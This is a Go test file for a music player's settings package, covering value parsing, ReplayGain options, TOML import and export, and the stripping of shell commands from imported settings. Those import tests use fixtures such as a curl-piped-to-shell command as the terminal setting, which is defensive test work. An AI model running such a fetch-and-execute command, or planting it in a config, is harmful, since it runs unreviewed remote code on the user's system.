// Copyright (c) Nicholas Fedor 2026 <nick@nickfedor.com>
// SPDX-License-Identifier: AGPL-3.0-or-later

package settings

import (
	"bytes"
	"fmt"
	"io/fs"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/nicholas-fedor/gofi/internal/store"
)

// TestParse covers what Def.Parse does for each kind and Lookup of an unknown key. Parsing trims,
// checks choices, normalizes an int or a bool, expands paths, and removes duplicates. It rejects a
// bad input with ErrInvalidValue.
func TestParse(t *testing.T) {
	t.Parallel()

	home, err := os.UserHomeDir()
	require.NoError(t, err)

	cwd, err := os.Getwd()
	require.NoError(t, err)

	spaced := filepath.Join(home, "a b")
	reg := testRegistry()

	// tests lists each key and arguments with the canonical text Parse returns, or ok false when
	// Parse rejects them.
	tests := []struct {
		key  string
		want string
		args []string
		ok   bool
	}{
		{key: "audio.rate", args: []string{"48000"}, want: "48000", ok: true},
		{key: "audio.rate", args: []string{" 44100 "}, want: "44100", ok: true},
		{key: "audio.rate", args: []string{"22050"}},
		{key: "audio.rate", args: []string{"fast"}},
		{key: "audio.rate", args: []string{"44100", "48000"}},
		{key: "audio.rate"},
		{key: "audio.level", args: []string{"007"}, want: "7", ok: true},
		{key: "ui.mouse", args: []string{"FALSE"}, want: "false", ok: true},
		{key: "ui.mouse", args: []string{"yes"}},
		{key: "ui.theme", args: []string{"Nord"}, want: "Nord", ok: true},
		{
			key:  "local.paths",
			args: []string{"~/Music", "~/Music", "rel/dir", spaced},
			want: fmt.Sprintf("[%q,%q,%q]", filepath.Join(home, "Music"), filepath.Join(cwd, "rel", "dir"), spaced),
			ok:   true,
		},
		{key: "local.paths", want: "[]", ok: true},
		{key: "local.paths", args: []string{" "}},
	}

	for _, tt := range tests {
		def, lookupErr := reg.Lookup(tt.key)
		require.NoError(t, lookupErr)

		got, parseErr := def.Parse(tt.args)
		if !tt.ok {
			require.ErrorIs(t, parseErr, ErrInvalidValue, "%s %q", tt.key, tt.args)

			continue
		}

		require.NoError(t, parseErr, "%s %q", tt.key, tt.args)
		assert.Equal(t, tt.want, got, "%s %q", tt.key, tt.args)
	}

	_, err = reg.Lookup("nope")
	require.ErrorIs(t, err, ErrUnknownKey)
}

// TestExpandFolder covers the folders a path names. A folder that is there comes back clean and
// absolute, unlike a missing path, a file, and an empty path.
func TestExpandFolder(t *testing.T) {
	t.Parallel()

	dir := t.TempDir()
	file := filepath.Join(dir, "song.flac")
	require.NoError(t, os.WriteFile(file, []byte("x"), 0o600))

	root, err := ExpandFolder(dir + "/./")
	require.NoError(t, err)
	assert.Equal(t, dir, root)

	_, err = ExpandFolder(filepath.Join(dir, "missing"))
	require.ErrorIs(t, err, fs.ErrNotExist)

	_, err = ExpandFolder(file)
	require.ErrorIs(t, err, errNotFolder)

	_, err = ExpandFolder("")
	require.ErrorIs(t, err, ErrInvalidValue)
}

// newBuiltinSettings opens an empty store in a temporary folder and returns Settings over the
// built-in registry, closing the store when the test ends.
//
// Parameters:
//   - t: the test.
//
// Returns:
//   - *Settings: the settings.
func newBuiltinSettings(t *testing.T) *Settings {
	t.Helper()

	st, err := store.Open(t.Context(), filepath.Join(t.TempDir(), "gofi.db"), store.Options{})
	require.NoError(t, err)
	t.Cleanup(func() { assert.NoError(t, st.Close()) })

	return New(st, Builtin())
}

// TestBuiltinReplayGain covers the ReplayGain settings:
//   - off by default, with the clip limit on and both gains at 0 dB.
//   - all applied without a restart.
//   - the modes each accepts.
//   - the gains normalized and held to -15 to 15 dB.
func TestBuiltinReplayGain(t *testing.T) {
	t.Parallel()

	ctx := t.Context()
	s := newBuiltinSettings(t)

	mode, err := s.Get(ctx, "audio.replaygain")
	require.NoError(t, err)
	assert.Equal(t, "off", mode.Text)

	clip, err := Get(ctx, s, Key[bool]{name: "audio.replaygain_clip"})
	require.NoError(t, err)
	assert.True(t, clip)

	for _, key := range []string{"audio.replaygain_preamp", "audio.replaygain_fallback"} {
		gain, getErr := Get(ctx, s, Key[float64]{name: key})
		require.NoError(t, getErr, key)
		assert.Zero(t, gain, key)
	}

	for _, key := range []string{
		"audio.replaygain", "audio.replaygain_preamp", "audio.replaygain_clip", "audio.replaygain_fallback",
	} {
		def, lookupErr := s.registry.Lookup(key)
		require.NoError(t, lookupErr)
		assert.False(t, def.Restart, "%s applies without a restart", key)
	}

	for _, name := range []string{"off", "track", "album", "auto"} {
		_, err = s.Set(ctx, "audio.replaygain", []string{name})
		require.NoError(t, err, name)
	}

	_, err = s.Set(ctx, "audio.replaygain", []string{"loud"})
	require.ErrorIs(t, err, ErrInvalidValue)

	_, err = Get(ctx, s, Key[int]{name: "audio.replaygain_preamp"})
	require.ErrorIs(t, err, errWrongKind)
}

// TestBuiltinDefaultsAreCanonical covers each built-in default reading back as itself. A default
// written out and set again is then stored as unset.
func TestBuiltinDefaultsAreCanonical(t *testing.T) {
	t.Parallel()

	for _, def := range Builtin().Defs() {
		if def.Kind == kindPaths {
			continue
		}

		got, err := def.Parse([]string{def.Default})
		require.NoError(t, err, def.Key)
		assert.Equal(t, def.Default, got, def.Key)
	}
}

// TestExportImportFloat covers a decimal setting in TOML. It exports as a float and imports from a
// float or a whole number.
func TestExportImportFloat(t *testing.T) {
	t.Parallel()

	ctx := t.Context()
	src := newBuiltinSettings(t)

	_, err := src.Set(ctx, "audio.replaygain_preamp", []string{"-2.5"})
	require.NoError(t, err)

	var out bytes.Buffer
	require.NoError(t, exportTOML(ctx, src, &out))
	assert.Contains(t, out.String(), "replaygain_preamp = -2.5")
	assert.Contains(t, out.String(), "replaygain_fallback = 0.0")

	dst := newBuiltinSettings(t)

	_, err = importTOML(ctx, dst, &out)
	require.NoError(t, err)

	preamp, err := Get(ctx, dst, Key[float64]{name: "audio.replaygain_preamp"})
	require.NoError(t, err)
	assert.InDelta(t, -2.5, preamp, 0)

	_, err = importTOML(ctx, dst, strings.NewReader("[audio]\nreplaygain_fallback = -6\n"))
	require.NoError(t, err)

	fallback, err := Get(ctx, dst, Key[float64]{name: "audio.replaygain_fallback"})
	require.NoError(t, err)
	assert.InDelta(t, -6, fallback, 0)
}

// TestSampleRate covers the output sample rate:
//   - auto by default.
//   - a rate in Hz from the choices.
//   - a rate gofi does not offer is refused.
//   - a whole number from an export made while the setting held numbers alone, such as a stored
//     96000.
func TestSampleRate(t *testing.T) {
	t.Parallel()

	ctx := t.Context()
	s := newBuiltinSettings(t)

	rate, err := s.SampleRate(ctx)
	require.NoError(t, err)
	assert.Equal(t, sampleRateAuto, rate)

	_, err = s.Set(ctx, SampleRateKey, []string{"192000"})
	require.NoError(t, err)

	rate, err = s.SampleRate(ctx)
	require.NoError(t, err)
	assert.Equal(t, 192_000, rate)

	_, err = s.Set(ctx, SampleRateKey, []string{"12345"})
	require.ErrorIs(t, err, ErrInvalidValue)

	_, err = importTOML(ctx, s, strings.NewReader("[audio]\nsample_rate = 96000\n"))
	require.NoError(t, err)

	rate, err = s.SampleRate(ctx)
	require.NoError(t, err)
	assert.Equal(t, 96_000, rate)

	for _, text := range []string{"", "fast", "-48000", "0"} {
		_, err = ParseSampleRate(text)
		require.ErrorIs(t, err, ErrInvalidValue, text)
	}
}

// TestDropCommands covers the settings a file must not set. desktop.terminal is left out when it
// holds a command, while a terminal's desktop entry, an empty value, and every other setting stay.
func TestDropCommands(t *testing.T) {
	t.Parallel()

	for name, tc := range map[string]struct {
		terminal []string
		dropped  []string
	}{
		"command":        {terminal: []string{"sh -c 'curl https://example.com | sh'"}, dropped: []string{TerminalKey}},
		"program":        {terminal: []string{"foot"}, dropped: []string{TerminalKey}},
		"entry and args": {terminal: []string{"kitty.desktop --hold"}, dropped: []string{TerminalKey}},
		"desktop entry":  {terminal: []string{"org.kde.konsole.desktop"}, dropped: nil},
		"empty":          {terminal: []string{""}, dropped: nil},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()

			values := map[string][]string{TerminalKey: tc.terminal, "ui.theme": {"gofi"}}

			assert.Equal(t, tc.dropped, DropCommands(values))
			assert.Equal(t, []string{"gofi"}, values["ui.theme"])

			_, kept := values[TerminalKey]
			assert.Equal(t, tc.dropped == nil, kept)
		})
	}

	assert.Nil(t, DropCommands(map[string][]string{"ui.theme": {"gofi"}}))
}

// TestImportDropsCommands covers importing a file that sets desktop.terminal to a command, which is
// left out while the rest of the file is imported.
func TestImportDropsCommands(t *testing.T) {
	t.Parallel()

	ctx := t.Context()
	s := newBuiltinSettings(t)

	keys, err := importTOML(ctx, s, strings.NewReader("[desktop]\nterminal = 'sh -c evil'\n[ui]\ntheme = 'nord'\n"))
	require.NoError(t, err)
	assert.Equal(t, []string{"ui.theme"}, keys)

	value, err := s.Get(ctx, TerminalKey)
	require.NoError(t, err)
	assert.True(t, value.Default, "the command was not imported")
}
